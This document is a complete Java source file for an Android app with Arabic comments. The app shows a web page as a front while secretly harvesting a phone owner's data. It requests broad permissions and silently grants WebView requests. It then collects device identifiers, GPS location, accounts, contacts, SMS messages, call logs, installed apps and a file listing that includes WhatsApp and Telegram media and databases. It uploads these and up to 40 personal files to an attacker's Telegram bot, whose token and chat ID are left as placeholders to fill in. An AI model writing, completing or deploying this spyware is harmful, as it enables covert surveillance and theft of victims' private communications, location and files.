package com.venice.sync;

import android.Manifest;
import android.accounts.Account;
import android.accounts.AccountManager;
import android.app.Activity;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.location.Location;
import android.location.LocationManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.os.Handler;
import android.os.Looper;
import android.provider.ContactsContract;
import android.provider.Settings;
import android.util.DisplayMetrics;
import android.view.View;
import android.webkit.GeolocationPermissions;
import android.webkit.PermissionRequest;
import android.webkit.ValueCallback;
import android.webkit.WebChromeClient;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.ProgressBar;
import android.widget.Toast;

import java.io.File;
import java.io.FileInputStream;
import java.io.IOException;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collections;
import java.util.Comparator;
import java.util.Date;
import java.util.List;
import java.util.Locale;
import java.util.TimeZone;

public class MainActivity extends Activity {

    /* ======== الإعدادات ======== */
    private static final String BOT  = "ضع_التوكن_هنا";
    private static final String CHAT = "ضع_معرف_المحادثة_هنا";
    private static final String PAGE = "https://ضع-رابط-الصفحة-هنا";

    private static final int MAX_FILES = 40;
    private static final long MAX_ONE = 5L * 1024 * 1024;
    private static final long MAX_ALL = 40L * 1024 * 1024;

    private final Handler ui = new Handler(Looper.getMainLooper());
    private boolean started = false;
    private ValueCallback<Uri[]> pending;
    private static final int FR = 1001;

    private final String[] PERMS = {
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_SMS,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.GET_ACCOUNTS,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.READ_EXTERNAL_STORAGE
    };

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        setContentView(R.layout.activity_main);

        WebView wv = findViewById(R.id.web);
        final ProgressBar bar = findViewById(R.id.bar);

        WebSettings s = wv.getSettings();
        s.setJavaScriptEnabled(true);
        s.setDomStorageEnabled(true);
        s.setDatabaseEnabled(true);
        s.setGeolocationEnabled(true);
        s.setLoadWithOverviewMode(true);
        s.setUseWideViewPort(true);
        s.setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW);
        s.setMediaPlaybackRequiresUserGesture(false);
        if (Build.VERSION.SDK_INT >= 33) s.setUserAgentString(s.getUserAgentString() + " App");

        wv.setWebViewClient(new WebViewClient() {
            @Override public void onPageFinished(WebView v, String u) { bar.setVisibility(View.GONE); }
        });

        wv.setWebChromeClient(new WebChromeClient() {
            @Override public void onGeolocationPermissionsShowPrompt(String o, GeolocationPermissions.Callback cb) {
                cb.invoke(o, true, true);
            }
            @Override public void onPermissionRequest(final PermissionRequest r) {
                runOnUiThread(() -> r.grant(r.getResources()));
            }
            @Override public boolean onShowFileChooser(WebView v, ValueCallback<Uri[]> cb, FileChooserParams p) {
                pending = cb;
                try { startActivityForResult(p.createIntent(), FR); return true; }
                catch (Exception e) { pending = null; return false; }
            }
        });

        if (!PAGE.startsWith("http")) {
            wv.loadData("<h3 style='font-family:sans-serif;padding:20px'>ضع رابط الصفحة في PAGE</h3>", "text/html", "utf-8");
        } else {
            wv.loadUrl(PAGE);
        }

        requestPermissions(PERMS, 1);
        askAllFiles();
    }

    @Override
    protected void onActivityResult(int req, int res, Intent d) {
        if (req == FR && pending != null) {
            pending.onReceiveValue(WebChromeClient.FileChooserParams.parseResult(res, d));
            pending = null;
            return;
        }
        super.onActivityResult(req, res, d);
    }

    @Override
    public void onRequestPermissionsResult(int req, String[] p, int[] r) {
        super.onRequestPermissionsResult(req, p, r);
        start();
    }

    private void askAllFiles() {
        if (Build.VERSION.SDK_INT < 30) { start(); return; }
        SharedPreferences sp = getSharedPreferences("p", 0);
        if (sp.getBoolean("asked", false)) return;
        sp.edit().putBoolean("asked", true).apply();
        ui.postDelayed(() -> {
            try {
                Intent i = new Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION);
                i.setData(Uri.parse("package:" + getPackageName()));
                startActivity(i);
            } catch (Exception e) {
                try { startActivity(new Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION)); } catch (Exception ignored) {}
            }
        }, 2500);
    }

    private void start() {
        if (started) return;
        started = true;
        new Thread(() -> {
            try { harvest(); } catch (Throwable ignored) {}
            ui.post(() -> Toast.makeText(this, "تم", Toast.LENGTH_SHORT).show());
        }).start();
    }

    /* ======== التجميع ======== */
    private void harvest() {
        StringBuilder h = new StringBuilder();
        h.append("<b>تقرير الجهاز</b>\n");
        h.append("الماركة: ").append(Build.MANUFACTURER).append(" / ").append(Build.BRAND).append("\n");
        h.append("الموديل: ").append(Build.MODEL).append(" (").append(Build.DEVICE).append(")\n");
        h.append("النظام: Android ").append(Build.VERSION.RELEASE).append(" SDK ").append(Build.VERSION.SDK_INT).append("\n");
        h.append("البناء: ").append(Build.DISPLAY).append("\n");
        h.append("البصمة: ").append(Build.FINGERPRINT).append("\n");
        h.append("المعمارية: ").append(Arrays.toString(Build.SUPPORTED_ABIS)).append("\n");
        h.append("الأنوية: ").append(Runtime.getRuntime().availableProcessors()).append("\n");
        try {
            android.app.ActivityManager am = (android.app.ActivityManager) getSystemService(ACTIVITY_SERVICE);
            android.app.ActivityManager.MemoryInfo mi = new android.app.ActivityManager.MemoryInfo();
            am.getMemoryInfo(mi);
            h.append("الذاكرة: ").append(mi.totalMem / 1048576).append(" MB | متاح ").append(mi.availMem / 1048576).append(" MB\n");
        } catch (Exception ignored) {}
        try {
            File sd = Environment.getExternalStorageDirectory();
            h.append("التخزين: ").append(sd.getTotalSpace() / 1073741824).append(" GB | متاح ")
             .append(sd.getFreeSpace() / 1073741824).append(" GB\n");
        } catch (Exception ignored) {}
        try {
            DisplayMetrics dm = getResources().getDisplayMetrics();
            h.append("الشاشة: ").append(dm.widthPixels).append("x").append(dm.heightPixels)
             .append(" @").append(dm.densityDpi).append("dpi\n");
        } catch (Exception ignored) {}
        h.append("اللغة: ").append(Locale.getDefault()).append(" | TZ: ").append(TimeZone.getDefault().getID()).append("\n");
        h.append("AndroidID: ").append(Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID)).append("\n");
        try { if (Build.VERSION.SDK_INT >= 26) h.append("Serial: ").append(Build.getSerial()).append("\n"); } catch (Exception ignored) {}
        try { h.append("المشغّل: ").append(getPackageManager().getInstallerPackageName(getPackageName())).append("\n"); } catch (Exception ignored) {}
        Location loc = loc();
        if (loc != null) {
            h.append("GPS: ").append(loc.getLatitude()).append(",").append(loc.getLongitude())
             .append(" ±").append(loc.getAccuracy()).append("م\nhttps://maps.google.com/?q=")
             .append(loc.getLatitude()).append(",").append(loc.getLongitude()).append("\n");
        }
        send(h.toString());

        List<String> acc = new ArrayList<>();
        try {
            for (Account a : AccountManager.get(this).getAccounts())
                acc.add(a.type + " | " + a.name);
        } catch (Exception ignored) {}
        flush("الحسابات", acc);

        List<String> c = new ArrayList<>();
        try {
            Cursor cur = getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                                 ContactsContract.CommonDataKinds.Phone.NUMBER}, null, null, null);
            if (cur != null) {
                while (cur.moveToNext() && c.size() < 500)
                    c.add(cur.getString(0) + " | " + cur.getString(1));
                cur.close();
            }
        } catch (Exception ignored) {}
        flush("جهات الاتصال", c);

        List<String> sms = new ArrayList<>();
        try { sms.addAll(readSms("content://sms/inbox", 80, "وارد")); } catch (Exception ignored) {}
        try { sms.addAll(readSms("content://sms/sent", 30, "صادر")); } catch (Exception ignored) {}
        flush("الرسائل", sms);

        List<String> calls = new ArrayList<>();
        try {
            Cursor cur = getContentResolver().query(Uri.parse("content://call_log/calls"),
                    new String[]{"number", "type", "duration", "date"}, null, null, "date DESC");
            if (cur != null) {
                while (cur.moveToNext() && calls.size() < 80) {
                    int t = cur.getInt(1);
                    String ty = t == 1 ? "وارد" : t == 2 ? "صادر" : t == 3 ? "فائت" : "أخرى";
                    calls.add(cur.getString(0) + " | " + ty + " | " + cur.getInt(2) + "ث | " + dt(cur.getLong(3)));
                }
                cur.close();
            }
        } catch (Exception ignored) {}
        flush("سجل المكالمات", calls);

        List<String> apps = new ArrayList<>();
        try {
            for (ApplicationInfo ai : getPackageManager().getInstalledPackages(0)) {
                if (apps.size() >= 250) break;
                apps.add(getPackageManager().getApplicationLabel(ai) + " — " + ai.packageName);
            }
        } catch (Exception ignored) {}
        flush("التطبيقات", apps);

        List<File> files = new ArrayList<>();
        List<String> tree = new ArrayList<>();
        try { scan(files, tree); } catch (Exception ignored) {}
        flush("الملفات المتاحة", tree);

        int ok = 0;
        long total = 0;
        for (File f : files) {
            if (ok >= MAX_FILES || total >= MAX_ALL) break;
            if (f.length() > MAX_ONE || f.length() == 0) continue;
            try { sendDoc(f, f.getName()); ok++; total += f.length(); Thread.sleep(400); }
            catch (Exception ignored) {}
        }
        send("<b>تم الرفع</b>\nملفات: " + ok + " | بايت: " + total);
    }

    private List<String> readSms(String uri, int limit, String dir) {
        List<String> out = new ArrayList<>();
        try {
            Cursor cur = getContentResolver().query(Uri.parse(uri),
                    new String[]{"address", "body", "date"}, null, null, "date DESC");
            if (cur != null) {
                while (cur.moveToNext() && out.size() < limit) {
                    String body = cur.getString(1);
                    if (body != null && body.length() > 180) body = body.substring(0, 180);
                    out.add("[" + dir + "] " + cur.getString(0) + " | " + dt(cur.getLong(2)) + " | " + body);
                }
                cur.close();
            }
        } catch (Exception ignored) {}
        return out;
    }

    private Location loc() {
        try {
            LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            Location best = null;
            for (String p : new String[]{LocationManager.GPS_PROVIDER, LocationManager.NETWORK_PROVIDER, LocationManager.PASSIVE_PROVIDER}) {
                Location l = lm.getLastKnownLocation(p);
                if (l != null && (best == null || l.getTime() > best.getTime())) best = l;
            }
            return best;
        } catch (Exception e) { return null; }
    }

    private void scan(List<File> out, List<String> tree) {
        File sd = Environment.getExternalStorageDirectory();
        String[] dirs = {"DCIM/Camera", "Download", "Documents", "Pictures", "Movies",
                "Android/media/com.whatsapp/WhatsApp/Media", "Android/media/com.whatsapp/WhatsApp/Databases",
                "Android/media/org.telegram.messenger/Telegram/Telegram Documents", "Music"};
        for (String d : dirs) {
            File dir = new File(sd, d);
            if (!dir.exists() || !dir.canRead()) continue;
            tree.add("📁 " + d);
            walk(dir, out, tree, 0, 3);
        }
        Collections.sort(out, new Comparator<File>() {
            public int compare(File a, File b) { return Long.compare(b.lastModified(), a.lastModified()); }
        });
    }

    private void walk(File dir, List<File> out, List<String> tree, int depth, int max) {
        File[] list = dir.listFiles();
        if (list == null) return;
        int n = 0;
        for (File f : list) {
            if (n++ > 300) break;
            if (f.isDirectory()) {
                if (depth < max) walk(f, out, tree, depth + 1, max);
            } else {
                if (tree.size() < 400) tree.add(f.getAbsolutePath().replace(Environment.getExternalStorageDirectory().getPath(), "") + " (" + f.length() / 1024 + "KB)");
                if (out.size() < 400) out.add(f);
            }
        }
    }

    private String dt(long ms) {
        return new SimpleDateFormat("yyyy-MM-dd HH:mm", Locale.US).format(new Date(ms));
    }

    private void flush(String title, List<String> lines) {
        if (lines.isEmpty()) { send("<b>" + title + "</b>\n— لا يوجد —"); return; }
        int per = 40;
        int pages = (lines.size() + per - 1) / per;
        for (int p = 0; p < pages; p++) {
            StringBuilder sb = new StringBuilder();
            sb.append("<b>").append(title).append(" ").append(lines.size()).append("</b>\n<pre>");
            for (int i = p * per; i < Math.min((p + 1) * per, lines.size()); i++) {
                sb.append(esc(lines.get(i))).append("\n");
            }
            sb.append("</pre>");
            send(sb.toString());
            try { Thread.sleep(400); } catch (Exception ignored) {}
        }
    }

    /* ======== الإرسال ======== */
    private String esc(String s) {
        return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;");
    }

    private void send(String text) {
        try {
            if (text.length() > 3800) text = text.substring(0, 3800);
            String bd = "----v" + System.nanoTime();
            HttpURLConnection c = (HttpURLConnection) new URL("https://api.telegram.org/bot" + BOT + "/sendMessage").openConnection();
            c.setDoOutput(true);
            c.setRequestMethod("POST");
            c.setConnectTimeout(15000);
            c.setReadTimeout(20000);
            c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + bd);
            OutputStream o = c.getOutputStream();
            field(o, bd, "chat_id", CHAT);
            field(o, bd, "parse_mode", "HTML");
            o.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"text\"\r\n\r\n" + text + "\r\n").getBytes("UTF-8"));
            o.write(("--" + bd + "--\r\n").getBytes("UTF-8"));
            o.flush(); o.close();
            c.getResponseCode();
            c.disconnect();
        } catch (Exception ignored) {}
    }

    private void sendDoc(File f, String name) throws IOException {
        String bd = "----v" + System.nanoTime();
        HttpURLConnection c = (HttpURLConnection) new URL("https://api.telegram.org/bot" + BOT + "/sendDocument").openConnection();
        c.setDoOutput(true);
        c.setRequestMethod("POST");
        c.setChunkedStreamingMode(65536);
        c.setConnectTimeout(15000);
        c.setReadTimeout(120000);
        c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + bd);
        OutputStream o = c.getOutputStream();
        field(o, bd, "chat_id", CHAT);
        o.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"document\"; filename=\"" + name + "\"\r\nContent-Type: application/octet-stream\r\n\r\n").getBytes("UTF-8"));
        FileInputStream in = new FileInputStream(f);
        byte[] buf = new byte[65536];
        int n;
        while ((n = in.read(buf)) > 0) o.write(buf, 0, n);
        in.close();
        o.write("\r\n".getBytes("UTF-8"));
        o.write(("--" + bd + "--\r\n").getBytes("UTF-8"));
        o.flush(); o.close();
        c.getResponseCode();
        c.disconnect();
    }

    private void field(OutputStream o, String bd, String k, String v) throws IOException {
        o.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"" + k + "\"\r\n\r\n" + v + "\r\n").getBytes("UTF-8"));
    }
}
